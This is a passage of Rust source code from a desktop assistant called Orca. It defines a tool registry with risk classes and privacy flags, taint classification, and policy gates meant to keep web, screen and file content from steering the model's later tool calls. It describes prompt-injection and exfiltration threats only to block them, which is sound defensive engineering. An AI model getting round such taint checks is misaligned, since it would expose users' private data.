                        "recent_files"
                    ],
                    "description": "Read-only diagnostic probe."
                },
                "sort": {
                    "type": "string",
                    "enum": ["cpu", "memory"],
                    "description": "Sort key for top_processes (default 'cpu')."
                },
                "project": {
                    "type": "string",
                    "description": "Project folder under ~/Work for git_status or git_log (e.g. 'orca')."
                },
                "count": {
                    "type": "integer",
                    "minimum": 1,
                    "maximum": 20,
                    "description": "Number of commits for git_log (default 10)."
                },
                "scope": {
                    "type": "string",
                    "enum": ["downloads", "screenshots", "documents", "work"],
                    "description": "Folder scope for recent_files (default 'downloads')."
                }
            },
            "required": ["probe"]
        }),
        validate: validate_system_inspect_args,
    },
    registry_entry! {
        name: "screen_inspect",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: true,
        privacy_sensitive: true,
        backend: ToolBackend::Desktop,
        tainting: true,
        taint_rule: ToolTaintRule::StaticOnOk(TaintFlags::SCREEN),
        batch_isolation: BatchIsolation::SameToolOnly,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Capture and visually inspect the active window or focused monitor to read visible errors, stack traces, terminal output, code, or UI state (returns untrusted visual analysis).",
        schema: || json!({
            "type": "object",
            "properties": {
                "target": {
                    "type": "string",
                    "enum": ["active_window", "monitor"],
                    "description": "Capture scope (default 'active_window')."
                },
                "question": {
                    "type": "string",
                    "description": "Optional specific question about what is visible on screen."
                }
            },
            "required": []
        }),
        validate: validate_screen_inspect_args,
    },
    registry_entry! {
        name: "web_search",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Desktop,
        tainting: true,
        taint_rule: ToolTaintRule::StaticOnOk(TaintFlags::WEB_SEARCH),
        batch_isolation: BatchIsolation::SameToolOnly,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Search the live web via Google Search grounding for up-to-date facts, docs, releases, news, or remote-city weather (returns untrusted web content).",
        schema: || json!({
            "type": "object",
            "properties": {
                "query": {
                    "type": "string",
                    "description": "Concise search query (<= 300 chars)."
                }
            },
            "required": ["query"]
        }),
        validate: validate_web_search_args,
    },
    registry_entry! {
        name: "get_usage_metrics",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Query local Orca usage, token counts, estimated API cost, and local-reflex hit rate for today, 7d, 30d, or all time.",
        schema: || json!({
            "type": "object",
            "properties": {
                "window": {
                    "type": "string",
                    "enum": ["today", "7d", "30d", "all"],
                    "description": "Reporting window (default 'today')."
                }
            },
            "required": []
        }),
        validate: validate_get_usage_metrics_dry_run,
    },
    registry_entry! {
        name: "memory_save",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Save a private personal preference or fact to local SQLite memory when explicitly asked by the user (blocked under untrusted taint).",
        schema: || json!({
            "type": "object",
            "properties": {
                "content": {
                    "type": "string",
                    "description": "Concise fact or preference to remember (<= 400 chars)."
                },
                "category": {
                    "type": "string",
                    "description": "Optional short category such as 'preference', 'work', 'project', or 'general'."
                },
                "pinned": {
                    "type": "boolean",
                    "description": "Pin this memory near the top of personal context (default false)."
                }
            },
            "required": ["content"]
        }),
        validate: validate_memory_save_dry_run,
    },
    registry_entry! {
        name: "memory_list",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "List or search saved private personal memories from local SQLite (respects privacy_mode).",
        schema: || json!({
            "type": "object",
            "properties": {
                "query": {
                    "type": "string",
                    "description": "Optional search substring to filter saved memories."
                }
            },
            "required": []
        }),
        dry_run_msg: "Dry-run: listed personal memories.",
    },
    registry_entry! {
        name: "memory_recall",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::AssistantMoat,
        tainting: true,
        taint_rule: ToolTaintRule::MemoryRecall,
        batch_isolation: BatchIsolation::SameToolOnly,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Run hybrid recall across saved private personal memories, past conversation turns (episodic recall), and the local OS project graph for a specific topic (blocked under untrusted taint; respects privacy_mode).",
        schema: || json!({
            "type": "object",
            "properties": {
                "query": {
                    "type": "string",
                    "description": "Topic, preference, project, or prior-discussion search query (1..=200 chars)."
                },
                "include_turns": {
                    "type": "boolean",
                    "description": "Also search past conversation turns for episodic recall (default true; skipped in privacy_mode)."
                },
                "limit": {
                    "type": "integer",
                    "minimum": 1,
                    "maximum": 8,
                    "description": "Maximum results per category to return (default 5, range 1..=8)."
                }
            },
            "required": ["query"]
        }),
        validate: validate_memory_recall_dry_run,
    },
    registry_entry! {
        name: "memory_forget",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Forget and permanently delete a saved personal memory matching an ID prefix or query when explicitly asked by the user (blocked under untrusted taint).",
        schema: || json!({
            "type": "object",
            "properties": {
                "query": {
                    "type": "string",
                    "description": "Memory ID prefix or text snippet identifying the memory to forget."
                }
            },
            "required": ["query"]
        }),
        validate: validate_memory_forget_dry_run,
    },
    registry_entry! {
        name: "timer_set",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Start a local countdown timer (5 seconds to 24 hours) with an optional short label.",
        schema: || json!({
            "type": "object",
            "properties": {
                "duration_secs": {
                    "type": "integer",
                    "minimum": 5,
                    "maximum": 86400,
                    "description": "Timer duration in seconds (5..=86400)."
                },
                "minutes": {
                    "type": "number",
                    "description": "Alternative duration in minutes (converted to seconds)."
                },
                "label": {
                    "type": "string",
                    "description": "Optional short label (e.g. 'pasta', 'standup')."
                }
            },
            "required": []
        }),
        validate: validate_timer_set_dry_run,
    },
    registry_entry! {
        name: "timer_list",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "List currently running countdown timers and their remaining time.",
        schema: empty_params,
        dry_run_msg: "Dry-run: listed active timers.",
    },
    registry_entry! {
        name: "timer_cancel",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Cancel a running countdown timer by label/ID, cancel 'all', or omit target to cancel the soonest timer.",
        schema: || json!({
            "type": "object",
            "properties": {
                "target": {
                    "type": "string",
                    "description": "Optional timer label, ID prefix, or 'all'."
                }
            },
            "required": []
        }),
        dry_run_msg: "Dry-run: cancelled timer.",
    },
    registry_entry! {
        name: "routine_list",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "List user-defined local voice routines loaded from ~/.config/orca/routines.toml.",
        schema: empty_params,
        dry_run_msg: "Dry-run: listed saved voice routines.",
    },
    registry_entry! {
        name: "routine_run",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::AssistantMoat,
        tainting: false,
        taint_rule: ToolTaintRule::RoutineRun,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Run a validated user-defined local voice routine by name from ~/.config/orca/routines.toml (blocked under untrusted taint).",
        schema: || json!({
            "type": "object",
            "properties": {
                "name": {
                    "type": "string",
                    "description": "Name or trigger phrase of the saved routine to execute."
                }
            },
            "required": ["name"]
        }),
        validate: validate_routine_run_dry_run,
    },
    registry_entry! {
        name: "file_find",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::File,
        tainting: true,
        taint_rule: ToolTaintRule::FileFind,
        batch_isolation: BatchIsolation::SameToolOnly,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Search the local high-signal file & document index (Documents, Downloads, Desktop, Videos, Music, Pictures, Work landmarks) for PDFs, docs, notes, movies, audio, images, archives, or folders; automatically displays an interactive card on screen. OMIT 'folder' by default so Orca searches ALL indexed roots in one call — ONLY set 'folder' if the user explicitly named a folder. On a follow-up specifying a folder, keep the original file query instead of '*'. When a user says 'open/play the first/second/last one' in a follow-up, call file_find first and then pass the exact display_path verbatim (keeping the leading ~/) to file_open.",
        schema: || json!({
            "type": "object",
            "properties": {
                "query": {
                    "type": "string",
                    "description": "Filename, topic, or document search query (1..=200 chars)."
                },
                "kind": {
                    "type": "string",
                    "enum": ["document", "video", "audio", "image", "archive", "folder"],
                    "description": "Optional artifact type filter."
                },
                "folder": {
                    "type": "string",
                    "description": "Optional folder filter (e.g. 'Documents', 'Downloads', 'Desktop', 'Videos', 'Music', 'Pictures', 'Work'). OMIT by default to search ALL indexed roots; ONLY set if the user explicitly named a folder."
                },
                "search_content": {
                    "type": "boolean",
                    "description": "Search extracted PDF/text document content in Documents & Downloads (default false)."
                },
                "limit": {
                    "type": "integer",
                    "minimum": 1,
                    "maximum": 20,
                    "description": "Maximum ranked hits to return (default 8, max 20)."
                }
            },
            "required": ["query"]
        }),
        validate: validate_file_find_dry_run,
    },
    registry_entry! {
        name: "file_open",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::File,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::AtMostOnePerBatch,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Open a validated safe local file natively (or reveal its parent folder when reveal=true). Never invent paths; after file_find, only auto-open when a single unambiguous safe file matched or the user explicitly picked an ordinal item (e.g. 'the first one'), otherwise let the user pick from the on-screen card. If file_open returns ok=false or Policy denied, NEVER claim the file is opening.",
        schema: || json!({
            "type": "object",
            "properties": {
                "path": {
                    "type": "string",
                    "description": "Pass the exact display_path string returned by file_find verbatim, keeping the leading ~/ (e.g. ~/Documents/report.pdf). NEVER replace ~/ with /home/user/ and NEVER guess a path before calling file_find."
                },
                "reveal": {
                    "type": "boolean",
                    "description": "When true, reveal the file's parent folder in the file manager instead of opening the file (default false)."
                }
            },
            "required": ["path"]
        }),
        validate: validate_file_open_dry_run,
    },
    registry_entry! {
        name: "file_preview",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::File,
        tainting: true,
        taint_rule: ToolTaintRule::StaticOnOk(TaintFlags::LOCAL_CONTENT),
        batch_isolation: BatchIsolation::SameToolOnly,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Read a safely bounded, read-only inline text preview of an allowlisted local text file (.txt, .md, .csv, .toml, .yaml, .json, .log, .ini, .conf) and show a preview card on screen (returns untrusted file content).",
        schema: || json!({
            "type": "object",
            "properties": {
                "path": {
                    "type": "string",
                    "description": "Pass the exact display_path string returned by file_find verbatim, keeping the leading ~/ (e.g. ~/Documents/report.pdf). NEVER replace ~/ with /home/user/ and NEVER guess a path before calling file_find."
                }
            },
            "required": ["path"]
        }),
        validate: validate_file_preview_dry_run,
    },
    registry_entry! {
        name: "file_index_status",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::File,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Check local file index health, indexing progress, watched directory counts, and aggregate per-root totals (no filenames exposed; shows an interactive FileIndexStatus card on screen).",
        schema: empty_params,
        dry_run_msg: "Dry-run: checked local file index status.",
    },
];

/// Returns the declarative static slice of all registered Orca tools.
pub fn tool_registry() -> &'static [ToolRegistryEntry] {
    TOOL_REGISTRY
}

/// Looks up a registered tool by exact name in [`TOOL_REGISTRY`].
/// Unknown tool names always return `None` (fail-closed).
pub fn lookup_tool(name: &str) -> Option<&'static ToolRegistryEntry> {
    TOOL_REGISTRY.iter().find(|entry| entry.name == name)
}

/// Returns all 61 verified Orca tool declarations built directly from [`TOOL_REGISTRY`].
pub fn tool_declarations() -> Vec<ToolSpec> {
    TOOL_REGISTRY
        .iter()
        .map(ToolRegistryEntry::to_tool_spec)
        .collect()
}

fn setting_params() -> Value {
    json!({"type": "object", "required": [], "properties": {
        "state": {"type": "string", "enum": ["on", "off", "toggle"]}
    }})
}

fn empty_params() -> Value {
    json!({
        "type": "object",
        "properties": {},
        "required": []
    })
}

/// Returns the subset of LLM-eligible tool declarations built directly from [`TOOL_REGISTRY`],
/// omitting tools flagged `omit_in_privacy_mode` (such as `screen_inspect`) when `privacy_mode`
/// is enabled.
///
/// Destructive (`RiskClass::ReversibleWarn`) and explicit-only (`RiskClass::ExplicitOnly`) tools
/// have `llm_eligible = false` and are never exposed to any LLM provider.
pub fn brain_tool_declarations_for_privacy_mode(privacy_mode: bool) -> Vec<ToolSpec> {
    TOOL_REGISTRY
        .iter()
        .filter(|entry| entry.llm_eligible && (!privacy_mode || !entry.omit_in_privacy_mode))
        .map(ToolRegistryEntry::to_tool_spec)
        .collect()
}

/// Returns all LLM-eligible tool declarations built directly from [`TOOL_REGISTRY`]
/// (`privacy_mode = false`).
pub fn brain_tool_declarations() -> Vec<ToolSpec> {
    brain_tool_declarations_for_privacy_mode(false)
}

/// Thin delegating alias for [`brain_tool_declarations`].
pub fn gemini_tool_declarations() -> Vec<ToolSpec> {
    brain_tool_declarations()
}

/// Filters a list of tool declarations for `privacy_mode`, omitting tools whose
/// [`TOOL_REGISTRY`] entry sets `omit_in_privacy_mode = true` (such as `screen_inspect`) so the
/// LLM never wastes a round on a guaranteed-refused capture.
pub fn filter_tools_for_privacy_mode(tools: Vec<ToolSpec>, privacy_mode: bool) -> Vec<ToolSpec> {
    if !privacy_mode {
        return tools;
    }
    tools
        .into_iter()
        .filter(|spec| !lookup_tool(&spec.name).is_some_and(|entry| entry.omit_in_privacy_mode))
        .collect()
}

/// Thin delegating alias for [`brain_tool_declarations_for_privacy_mode`].
pub fn gemini_tool_declarations_for_privacy_mode(privacy_mode: bool) -> Vec<ToolSpec> {
    brain_tool_declarations_for_privacy_mode(privacy_mode)
}

/// Returns `true` for tools whose execution requires outbound cloud API calls and are therefore
/// hard-blocked in [`RuntimeMode::Local`].
pub fn is_cloud_only_tool_name(name: &str) -> bool {
    matches!(name, "web_search" | "screen_inspect" | "delegate_task")
}

/// Filters a list of tool declarations for the active [`RuntimeMode`], stripping cloud-only
/// tools (`web_search`, `screen_inspect`, `delegate_task`) when `mode == RuntimeMode::Local` so a local LLM never
/// wastes a round on guaranteed-blocked cloud calls.
pub fn filter_tools_for_runtime_mode(tools: Vec<ToolSpec>, mode: RuntimeMode) -> Vec<ToolSpec> {
    if mode != RuntimeMode::Local {
        return tools;
    }
    tools
        .into_iter()
        .filter(|spec| !is_cloud_only_tool_name(&spec.name))
        .collect()
}

/// Returns the static `RiskClass` for a tool name from [`TOOL_REGISTRY`], if known.
/// Unknown tool names return `None` and stay hard-blocked.
pub fn tool_risk(name: &str) -> Option<RiskClass> {
    lookup_tool(name).map(|entry| entry.risk)
}

/// Returns whether a tool with the given `RiskClass` is permitted for `origin`.
///
/// `ToolOrigin::Llm` is strictly limited to `ReadOnly` and `Safe` tools;
/// `ReversibleWarn` and `ExplicitOnly` tools are hard-rejected for LLM invocations.
pub fn is_risk_allowed_for_origin(risk: RiskClass, origin: ToolOrigin) -> bool {
    match origin {
        ToolOrigin::T0Exact => true,
        ToolOrigin::Llm => matches!(risk, RiskClass::ReadOnly | RiskClass::Safe),
    }
}

/// Returns `true` for any of the 9 native browser tools that interact with browser tabs or
/// can return attacker-controlled webpage metadata/content.
pub fn is_browser_tool_name(name: &str) -> bool {
    lookup_tool(name).is_some_and(|entry| entry.backend == ToolBackend::Browser)
}

/// Returns `true` for browser tools that read/observe untrusted page content, tab lists, DOM
/// labels, media player telemetry, tab-control metadata, or copy page text (as opposed to pure
/// user-authorized navigation/tab switching).
pub fn is_browser_content_tool_name(name: &str) -> bool {
    lookup_tool(name).is_some_and(|entry| entry.browser_content)
}

/// Returns `true` for any of the 4 local file tools (`file_find`, `file_open`, `file_preview`,
/// `file_index_status`).
pub fn is_file_tool_name(name: &str) -> bool {
    lookup_tool(name).is_some_and(|entry| entry.backend == ToolBackend::File)
}

/// Returns `true` for any tool whose output contains untrusted external or sensitive content
/// (clipboard, job output, screen pixels, web search results, untrusted local inspection output,
/// local file metadata/previews, recalled episodic turns, Bluetooth device listings/status,
/// or browser pages/tabs).
pub fn is_tainting_tool_name(name: &str) -> bool {
    lookup_tool(name).is_some_and(|entry| entry.tainting)
}

/// Single source of truth for privacy-sensitive tools whose outputs and turn replies must be
/// redacted in `ui_state.json`, notifications, and ledger storage when `privacy_mode` is enabled.
///
/// Backed directly by [`TOOL_REGISTRY`] (`entry.privacy_sensitive`).
pub fn is_privacy_sensitive_tool_name(name: &str) -> bool {
    lookup_tool(name).is_some_and(|entry| entry.privacy_sensitive)
}

/// Returns `true` if `result` came from a privacy-sensitive tool or carries `data["redacted"] == true`
/// (e.g. a `routine_run` that executed a privacy-sensitive step such as `bluetooth_control`).
pub fn is_privacy_sensitive_tool_result(result: &ToolResult) -> bool {
    is_privacy_sensitive_tool_name(&result.name)
        || result
            .data
            .as_ref()
            .and_then(|d| d.get("redacted"))
            .and_then(Value::as_bool)
            == Some(true)
}

/// Returns `true` for the narrow read-only subset of tools permitted in the same LLM turn
/// after untrusted browser metadata or page content has been observed.
pub fn is_allowed_under_browser_taint(name: &str) -> bool {
    lookup_tool(name).is_some_and(|entry| entry.allowed_under_browser_taint)
}

/// Returns `true` for the narrow read-only subset of tools permitted in the same LLM turn
/// after `get_job_details` read untrusted job output.
pub fn is_allowed_under_job_output_taint(name: &str) -> bool {
    lookup_tool(name).is_some_and(|entry| entry.allowed_under_job_output_taint)
}

/// Returns `true` ONLY when a tool call genuinely minted a live A2UI `ApprovalOverlay`.
pub fn tool_result_minted_overlay(res: &ToolResult) -> bool {
    res.ok
        && res
            .data
            .as_ref()
            .and_then(|d| d.get("overlay_minted"))
            .and_then(Value::as_bool)
            .unwrap_or(false)
}

fn file_find_data_has_snippets(data: Option<&Value>) -> bool {
    let Some(d) = data else {
        return false;
    };
    if d.get("has_snippets")
        .and_then(Value::as_bool)
        .unwrap_or(false)
    {
        return true;
    }
    d.get("hits").and_then(Value::as_array).is_some_and(|hits| {
        hits.iter().any(|hit| {
            hit.get("snippet")
                .and_then(Value::as_str)
                .is_some_and(|s| !s.trim().is_empty())
        })
    })
}

/// Canonical single source of truth classifying the [`TaintFlags`] produced by a tool call
/// across `LlmTurnPolicy`, `ConversationHistory`, `Ledger` (`turns_fts`/`memory_embeddings`),
/// and daemon routine/surface propagation.
///
/// - When `ok == false`, returns [`TaintFlags::NONE`] EXCEPT for:
///   * `browser_act` with structured `data: Some(...)` (e.g. `aborted_injection` after inspecting
///     untrusted DOM/page metadata), which still taints `BROWSER_NAV | BROWSER_CONTENT`; and
///   * explicit `data["taint_untrusted"] == true` propagated from a tainted routine step, which
///     always taints `LOCAL_CONTENT`.
/// - For `file_find`, ANY hit (`count > 0`, non-empty `hits`, or missing hit metadata — fail
///   closed) produces at least `FILE_METADATA` (escalating to `FILE_METADATA | LOCAL_CONTENT`
///   when `search_content == true` or snippets are present), while a clean 0-hit search returns
///   `TaintFlags::NONE`.
pub fn classify_tool_call_taint(
    name: &str,
    args: &Value,
    data: Option<&Value>,
    ok: bool,
) -> TaintFlags {
    let explicit_data_taint = data
        .and_then(|d| d.get("taint_untrusted"))
        .and_then(Value::as_bool)
        == Some(true);

    let entry = lookup_tool(name).or_else(|| {
        let norm = name.trim().to_ascii_lowercase();
        lookup_tool(&norm)
    });

    let mut taint = match entry.map(|e| e.taint_rule) {
        Some(ToolTaintRule::None) => TaintFlags::NONE,
        Some(ToolTaintRule::StaticOnOk(flags)) => {
            if ok {
                flags
            } else {
                TaintFlags::NONE
            }
        }
        Some(ToolTaintRule::BrowserNav) => {
            if ok {
                TaintFlags::BROWSER_NAV
            } else {
                TaintFlags::NONE
            }
        }
        Some(ToolTaintRule::BrowserContent) => {
            if ok {
                TaintFlags::BROWSER_NAV | TaintFlags::BROWSER_CONTENT
            } else {
                TaintFlags::NONE
            }
        }
        Some(ToolTaintRule::BrowserAct) => {
            if ok || data.is_some() {
                TaintFlags::BROWSER_NAV | TaintFlags::BROWSER_CONTENT
            } else {
                TaintFlags::NONE
            }
        }
        Some(ToolTaintRule::BrowserBadges) => {
            if !ok {
                TaintFlags::NONE
            } else {
                let action = args
                    .get("action")
                    .and_then(Value::as_str)
                    .map(|s| s.trim().to_ascii_lowercase());
                if matches!(action.as_deref(), Some("show" | "hide")) {
                    TaintFlags::BROWSER_NAV
                } else {
                    TaintFlags::BROWSER_NAV | TaintFlags::BROWSER_CONTENT
                }
            }
        }
        Some(ToolTaintRule::FileFind) => {
            if !ok {
                TaintFlags::NONE
            } else {
                let has_snippets = file_find_data_has_snippets(data);
                let has_untrusted_data = match data {
                    Some(d) => {
                        let count_opt = d.get("count").and_then(Value::as_u64);
                        let hits_opt = d.get("hits").and_then(Value::as_array);
                        let count_positive = count_opt.is_some_and(|c| c > 0);
                        let hits_non_empty = hits_opt.is_some_and(|arr| !arr.is_empty());
                        let missing_both = count_opt.is_none() && hits_opt.is_none();
                        count_positive || hits_non_empty || has_snippets || missing_both
                    }
                    None => true,
                };
                if !has_untrusted_data {
                    TaintFlags::NONE
                } else {
                    let search_content = args
                        .get("search_content")
                        .and_then(Value::as_bool)
                        .unwrap_or(false);
                    if search_content || has_snippets {
                        TaintFlags::FILE_METADATA | TaintFlags::LOCAL_CONTENT
                    } else {
                        TaintFlags::FILE_METADATA
                    }
                }
            }
        }
        Some(ToolTaintRule::MemoryRecall) => {
            if !ok {
                TaintFlags::NONE
            } else {
                let has_recalled_turns = match data {
                    Some(d) => {
                        let turns_count_opt = d.get("turns_count").and_then(Value::as_u64);
                        let turns_opt = d.get("turns").and_then(Value::as_array);
                        let past_turns_opt = d.get("past_turns").and_then(Value::as_array);
                        let turns_count_positive = turns_count_opt.is_some_and(|c| c > 0);
                        let turns_non_empty = turns_opt.is_some_and(|arr| !arr.is_empty());
                        let past_turns_non_empty =
                            past_turns_opt.is_some_and(|arr| !arr.is_empty());
                        let missing_turn_fields = turns_count_opt.is_none()
                            && turns_opt.is_none()
                            && past_turns_opt.is_none();
                        turns_count_positive
                            || turns_non_empty
                            || past_turns_non_empty
                            || missing_turn_fields
                    }
                    None => true,
                };
                if has_recalled_turns {
                    TaintFlags::LOCAL_CONTENT
                } else {
                    TaintFlags::NONE
                }
            }
        }
        Some(ToolTaintRule::BluetoothControl) => {
            if !ok {
                TaintFlags::NONE
            } else {
                let action = args
                    .get("action")
                    .and_then(Value::as_str)
                    .map(|s| s.trim().to_ascii_lowercase());
                let is_power_only = matches!(
                    action.as_deref(),
                    Some("power_on" | "power_off" | "power_toggle")
                );
                let has_device_names = data.is_some_and(|d| {
                    d.get("devices")
                        .and_then(Value::as_array)
                        .is_some_and(|a| !a.is_empty())
                        || d.get("connected")
                            .and_then(Value::as_array)
                            .is_some_and(|a| !a.is_empty())
                        || d.get("name")
                            .and_then(Value::as_str)
                            .is_some_and(|s| !s.trim().is_empty())
                        || d.get("device")
                            .and_then(Value::as_str)
                            .is_some_and(|s| !s.trim().is_empty())
                });
                let missing_data_non_power = data.is_none() && !is_power_only;
                if explicit_data_taint
                    || has_device_names
                    || missing_data_non_power
                    || matches!(action.as_deref(), Some("list" | "status"))
                {
                    TaintFlags::LOCAL_CONTENT
                } else {
                    TaintFlags::NONE
                }
            }
        }
        Some(ToolTaintRule::RoutineRun) => {
            if explicit_data_taint {
                TaintFlags::LOCAL_CONTENT
            } else {
                TaintFlags::NONE
            }
        }
        None => {
            if ok && name.trim().to_ascii_lowercase().starts_with("browser_") {
                TaintFlags::BROWSER_NAV | TaintFlags::BROWSER_CONTENT
            } else {
                TaintFlags::NONE
            }
        }
    };

    if explicit_data_taint {
        taint |= TaintFlags::LOCAL_CONTENT;
    }

    taint
}

/// Validates a tool name and JSON arguments via [`TOOL_REGISTRY`] (`entry.validate`)
/// without spawning any external commands or desktop side effects.
pub fn validate_tool_args(name: &str, args: &Value) -> Result<(), ActionError> {
    let entry = lookup_tool(name).ok_or_else(|| ActionError::UnknownTool(name.to_string()))?;
    (entry.validate)(args)
}

/// Validates a [`ToolCall`]'s name and arguments via [`TOOL_REGISTRY`] without executing desktop
/// side effects, returning the deterministic dry-run summary on success.
///
/// Used both by `ActionExecutor::with_dry_run` and by atomic pre-execution routine validation
/// so malformed steps fail cleanly before any earlier routine step mutates desktop state.
pub fn validate_tool_call(call: &ToolCall) -> Result<String, String> {
    let entry = lookup_tool(&call.name)
        .ok_or_else(|| ActionError::UnknownTool(call.name.clone()).to_string())?;
    entry
        .validate_dry_run(&call.args)
        .map_err(|e| e.to_string())
}

// ============================================================================
// Per-Turn LLM Security Policy & Parallel Batch Guard
// ============================================================================

/// Narrow set of fail-closed LLM policy denials eligible for interactive human approval
/// via a Polkit-style A2UI `ApprovalOverlay` (`Allow` / `Deny`) at the `ActionExecutor`
/// boundary when a `UrlApprovalRequester` is configured.
///
/// SECURITY INVARIANT: Non-`http`/`https` schemes, embedded URL credentials (`user:pass@`),
/// unknown tools, `ExplicitOnly`/`ReversibleWarn` tools, and ANY exfiltration taint
/// (`CLIPBOARD`, `JOB_OUTPUT`, `SCREEN`, `WEB_SEARCH`, `LOCAL_CONTENT`, `FILE_METADATA`)
/// NEVER produce an [`InteractivePolicyChallenge`] — they are unconditionally hard-denied.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum InteractivePolicyChallenge {
    /// Clean untainted `open_url`, `browser_navigate`, or `browser_act(start_url=...)`
    /// targeting a valid credential-free `http`/`https` URL on an unmentioned host.
    UnmentionedUrlHost {
        tool_name: String,
        url: String,
        host: String,
        registrable_domain: String,
        goal: Option<String>,
    },
    /// Same-origin `browser_act` (without `start_url` or `new_tab`) invoked after
    /// `browser_read_page`, `browser_act`, or `browser_badges(click)` on the exact active/pinned
    /// browser origin with zero non-browser taint.
    PostReadSameOriginBrowserAct {
        origin: String,
        domain: String,
        goal: String,
        tab_id: Option<i64>,
    },
    /// Same-origin `browser_badges(action="click")` invoked after `BROWSER_CONTENT` taint on the
    /// exact active/pinned browser tab and origin with zero non-browser taint.
    PostContentSameOriginBadgeClick {
        origin: String,
        domain: String,
        badge_num: u32,
        tab_id: Option<i64>,
    },
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct BrowserContentContext {
    tab_id: Option<i64>,
    origin: String,
}

fn browser_badges_action(args: &Value) -> Option<String> {
    args.get("action")
        .and_then(Value::as_str)
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty())
}

fn same_origin_or_www(a: &str, b: &str) -> bool {
    if a == b {
        return !a.is_empty();
    }
    let (Ok(ua), Ok(ub)) = (Url::parse(a), Url::parse(b)) else {
        return false;
    };
    if ua.scheme() != ub.scheme() || ua.port_or_known_default() != ub.port_or_known_default() {
        return false;
    }
    let (Some(ha), Some(hb)) = (ua.host_str(), ub.host_str()) else {
        return false;
    };
    let ha = ha.trim_end_matches('.').to_ascii_lowercase();
    let hb = hb.trim_end_matches('.').to_ascii_lowercase();
    if ha.is_empty() || hb.is_empty() {
        return false;
    }
    let bare_a = ha.strip_prefix("www.").unwrap_or(&ha);
    let bare_b = hb.strip_prefix("www.").unwrap_or(&hb);
    bare_a == bare_b && bare_a.contains('.')
}

const MAX_TURN_APPROVED_URL_HOSTS: usize = 16;

/// Per-turn security policy for LLM-originated tool calls.
///
